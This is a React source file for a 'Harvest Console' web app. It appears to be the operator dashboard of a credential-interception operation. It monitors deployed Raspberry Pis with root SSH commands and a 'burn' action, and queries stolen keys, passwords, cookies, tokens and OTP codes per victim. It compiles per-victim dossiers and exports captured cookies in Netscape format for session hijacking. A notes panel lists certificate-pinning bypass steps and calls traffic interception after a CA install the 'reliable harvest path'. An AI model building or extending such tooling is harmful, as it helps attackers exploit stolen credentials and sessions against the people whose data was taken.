import { useCallback, useEffect, useState } from "react";
import {
  api,
  loadConfig,
  saveConfig,
  fmtTs,
  copyText,
  cookiesToNetscape,
} from "./api.js";

const VIEWS = [
  { id: "pis", label: "Online Pis" },
  { id: "data", label: "Harvest data" },
  { id: "stats", label: "Stats" },
  { id: "notes", label: "Pinning notes" },
  { id: "settings", label: "Settings" },
];

function Toast({ msg }) {
  if (!msg) return null;
  return <div className="toast show">{msg}</div>;
}

export default function App() {
  const [view, setView] = useState("pis");
  const [toast, setToast] = useState("");
  const [cfgOk, setCfgOk] = useState(!!loadConfig().workerUrl);
  const [pis, setPis] = useState([]);
  const [pollLabel, setPollLabel] = useState("idle");
  const [rows, setRows] = useState([]);
  const [stats, setStats] = useState([]);
  const [dossier, setDossier] = useState(null);
  const [filters, setFilters] = useState({
    site: "",
    pi: "",
    tid: "",
    type: "",
    q: "",
    min_priority: "",
  });
  const [settings, setSettings] = useState(loadConfig());

  const flash = (m) => {
    setToast(m);
    setTimeout(() => setToast(""), 1800);
  };

  const loadPis = useCallback(async () => {
    try {
      const data = await api.pis();
      setPis(data || []);
      const online = (data || []).filter((p) => p.online).length;
      setPollLabel(`${online} online / ${(data || []).length} known`);
    } catch (e) {
      setPollLabel("error");
      if (view === "pis") flash(e.message);
    }
  }, [view]);

  useEffect(() => {
    if (view === "pis") {
      loadPis();
      const t = setInterval(loadPis, 10000);
      return () => clearInterval(t);
    }
  }, [view, loadPis]);

  useEffect(() => {
    if (view === "stats") {
      api.stats().then(setStats).catch((e) => flash(e.message));
    }
  }, [view]);

  async function runQuery(extra = {}) {
    try {
      const params = { limit: 300, ...filters, ...extra };
      Object.keys(params).forEach((k) => {
        if (!params[k]) delete params[k];
      });
      const data = await api.query(params);
      setRows(data || []);
      setDossier(null);
    } catch (e) {
      flash(e.message);
    }
  }

  async function openDossier(tid) {
    if (!tid) return flash("tid required");
    try {
      setDossier(await api.dossier(tid));
    } catch (e) {
      flash(e.message);
    }
  }

  async function doBurn(hostname) {
    if (!confirm(`Request burn for ${hostname}?`)) return;
    try {
      const r = await api.burn(hostname);
      await copyText(r.ssh_cmd || "");
      flash("Burn recorded — SSH cmd copied");
    } catch (e) {
      flash(e.message);
    }
  }

  function saveSettings() {
    saveConfig(settings);
    setCfgOk(!!settings.workerUrl);
    flash("Saved");
  }

  return (
    <div id="app">
      <aside className="sidebar">
        <div className="brand">
          HARVEST <span>CONSOLE</span>
        </div>
        {VIEWS.map((v) => (
          <button
            key={v.id}
            className={`nav-btn ${view === v.id ? "active" : ""}`}
            onClick={() => setView(v.id)}
          >
            {v.label}
          </button>
        ))}
        <div style={{ flex: 1 }} />
        <div className="meta" style={{ padding: 8, fontSize: 11 }}>
          {cfgOk ? "configured" : "not configured"}
        </div>
      </aside>

      <section className="main">
        <div className="topbar">
          <h1>{VIEWS.find((v) => v.id === view)?.label}</h1>
          <span className={`pill ${pollLabel.includes("online") && !pollLabel.startsWith("0") ? "live" : ""}`}>
            {view === "pis" ? pollLabel : "PWA"}
          </span>
          <button className="btn" onClick={() => {
            if (view === "pis") loadPis();
            else if (view === "data") runQuery();
            else if (view === "stats") api.stats().then(setStats);
          }}>
            Refresh
          </button>
        </div>

        <div className="content">
          {view === "pis" && (
            <div className="cards">
              {!pis.length && (
                <div className="empty">No Pis have checked in yet.</div>
              )}
              {pis.map((p) => {
                const ssh =
                  p.ssh ||
                  (p.tailscale_ip
                    ? `ssh root@${p.tailscale_ip}`
                    : `ssh root@${p.hostname}`);
                return (
                  <div className="card" key={p.hostname}>
                    <h3>
                      <span className={`dot ${p.online ? "on" : ""}`} />
                      {p.hostname}
                    </h3>
                    <div className="meta">
                      status: {p.online ? "ONLINE" : "offline"}
                      <br />
                      last_seen: {fmtTs(p.last_seen)}
                      <br />
                      tailscale: {p.tailscale_ip || "—"}
                      <br />
                      public: {p.public_ip || "—"}
                      <br />
                      ssh: {ssh}
                    </div>
                    <div className="actions">
                      <button
                        className="btn primary"
                        onClick={async () => {
                          await copyText(ssh);
                          flash("SSH copied");
                        }}
                      >
                        Copy SSH
                      </button>
                      <button
                        className="btn"
                        onClick={() => {
                          setFilters((f) => ({ ...f, pi: p.hostname }));
                          setView("data");
                          setTimeout(() => runQuery({ pi: p.hostname }), 0);
                        }}
                      >
                        View harvest
                      </button>
                      <button
                        className="btn"
                        style={{ borderColor: "#7f1d1d", color: "#fca5a5" }}
                        onClick={() => doBurn(p.hostname)}
                      >
                        Burn
                      </button>
                    </div>
                  </div>
                );
              })}
            </div>
          )}

          {view === "data" && (
            <>
              <div className="toolbar">
                <input
                  placeholder="site"
                  value={filters.site}
                  onChange={(e) => setFilters({ ...filters, site: e.target.value })}
                />
                <input
                  placeholder="pi id"
                  value={filters.pi}
                  onChange={(e) => setFilters({ ...filters, pi: e.target.value })}
                />
                <input
                  placeholder="tid"
                  value={filters.tid}
                  onChange={(e) => setFilters({ ...filters, tid: e.target.value })}
                />
                <select
                  value={filters.type}
                  onChange={(e) => setFilters({ ...filters, type: e.target.value })}
                >
                  <option value="">all types</option>
                  {["keys", "creds", "field", "cookies", "storage", "tokens", "otp", "overlay_creds", "beacon", "dom"].map(
                    (t) => (
                      <option key={t}>{t}</option>
                    )
                  )}
                </select>
                <input
                  placeholder="search…"
                  value={filters.q}
                  onChange={(e) => setFilters({ ...filters, q: e.target.value })}
                />
                <select
                  value={filters.min_priority}
                  onChange={(e) =>
                    setFilters({ ...filters, min_priority: e.target.value })
                  }
                >
                  <option value="">any priority</option>
                  <option value="40">≥40</option>
                  <option value="60">≥60</option>
                  <option value="80">≥80</option>
                </select>
                <button className="btn primary" onClick={() => runQuery()}>
                  Query
                </button>
                <button
                  className="btn"
                  onClick={async () => {
                    const jar = rows
                      .filter((r) => r.type === "cookies")
                      .map((r) => {
                        try {
                          return typeof r.data === "string" ? JSON.parse(r.data) : r.data;
                        } catch {
                          return r.data;
                        }
                      });
                    await copyText(JSON.stringify(jar, null, 2));
                    flash("Cookie JSON copied");
                  }}
                >
                  Copy cookies JSON
                </button>
                <button
                  className="btn"
                  onClick={async () => {
                    let out = "";
                    for (const r of rows.filter((x) => x.type === "cookies")) {
                      let d = r.data;
                      try {
                        d = typeof d === "string" ? JSON.parse(d) : d;
                      } catch {
                        /* ignore */
                      }
                      out += cookiesToNetscape((d && d.cookie) || "", r.site || "") + "\n";
                    }
                    await copyText(out);
                    flash("Netscape cookies copied");
                  }}
                >
                  Copy Netscape
                </button>
                <button
                  className="btn"
                  onClick={() => openDossier(filters.tid)}
                >
                  Open dossier
                </button>
              </div>

              {dossier && (
                <div className="card" style={{ marginBottom: 14 }}>
                  <h3>Dossier {dossier.tid}</h3>
                  <div className="meta">sites: {(dossier.sites || []).join(", ")}</div>
                  <h4>Creds</h4>
                  <pre className="mono">{JSON.stringify(dossier.creds, null, 2)}</pre>
                  <h4>Cookies</h4>
                  <pre className="mono">{JSON.stringify(dossier.cookies, null, 2)}</pre>
                  <h4>Keys</h4>
                  <pre className="mono">{JSON.stringify(dossier.keys, null, 2)}</pre>
                </div>
              )}

              {!rows.length && !dossier && (
                <div className="empty">Run a query</div>
              )}
              {!!rows.length && (
                <table className="data">
                  <thead>
                    <tr>
                      <th>time</th>
                      <th>type</th>
                      <th>site</th>
                      <th>pi</th>
                      <th>tid</th>
                      <th>ip</th>
                      <th>data</th>
                    </tr>
                  </thead>
                  <tbody>
                    {rows.map((r) => (
                      <tr key={r.id || `${r.ts}-${r.type}-${r.tid}`}>
                        <td className="mono">{fmtTs(r.ts)}</td>
                        <td>
                          <span className={`badge ${r.type}`}>{r.type}</span>
                        </td>
                        <td>
                          {r.site || ""}
                          <div className="meta">{r.path || ""}</div>
                        </td>
                        <td className="mono">{r.pi || ""}</td>
                        <td className="mono">
                          <button
                            className="btn"
                            style={{ padding: "2px 6px", fontSize: 11 }}
                            onClick={() => openDossier(r.tid)}
                          >
                            {r.tid || "—"}
                          </button>
                        </td>
                        <td className="mono">{r.ip || ""}</td>
                        <td className="mono">
                          {typeof r.data === "string" ? r.data : JSON.stringify(r.data)}
                        </td>
                      </tr>
                    ))}
                  </tbody>
                </table>
              )}
            </>
          )}

          {view === "stats" && (
            <table className="data">
              <thead>
                <tr>
                  <th>type</th>
                  <th>site</th>
                  <th>pi</th>
                  <th>count</th>
                  <th>max pri</th>
                </tr>
              </thead>
              <tbody>
                {(stats || []).map((r, i) => (
                  <tr key={i}>
                    <td>{r.type}</td>
                    <td>{r.site}</td>
                    <td className="mono">{r.pi}</td>
                    <td>{r.c}</td>
                    <td>{r.max_pri}</td>
                  </tr>
                ))}
              </tbody>
            </table>
          )}

          {view === "notes" && (
            <div className="card" style={{ maxWidth: 720 }}>
              <h3>Certificate pinning (lab)</h3>
              <pre className="mono" style={{ whiteSpace: "pre-wrap" }}>
{`Android (rooted/emulator):
  objection -g <package> explore
  android sslpinning disable

Frida TrustManagerImpl bypass — lab only.
iOS: jailbreak + SSL Kill Switch / Frida nsspinningbypass.

Browser traffic after CA install is the reliable harvest path.
Pinned native apps need device control.`}
              </pre>
            </div>
          )}

          {view === "settings" && (
            <div className="settings card" style={{ maxWidth: 640 }}>
              <label>Worker URL</label>
              <input
                value={settings.workerUrl || ""}
                onChange={(e) =>
                  setSettings({ ...settings, workerUrl: e.target.value })
                }
                placeholder="https://harvest-api.xxx.workers.dev"
              />
              <label>API key</label>
              <input
                value={settings.apiKey || ""}
                onChange={(e) =>
                  setSettings({ ...settings, apiKey: e.target.value })
                }
                placeholder="same as wrangler secret API_KEY"
              />
              <div style={{ marginTop: 16 }}>
                <button className="btn primary" onClick={saveSettings}>
                  Save
                </button>
              </div>
              <p className="meta" style={{ marginTop: 16 }}>
                Install this PWA from the browser (Add to Home Screen / Install app).
                Config is stored in localStorage on this device.
              </p>
            </div>
          )}
        </div>
      </section>
      <Toast msg={toast} />
    </div>
  );
}
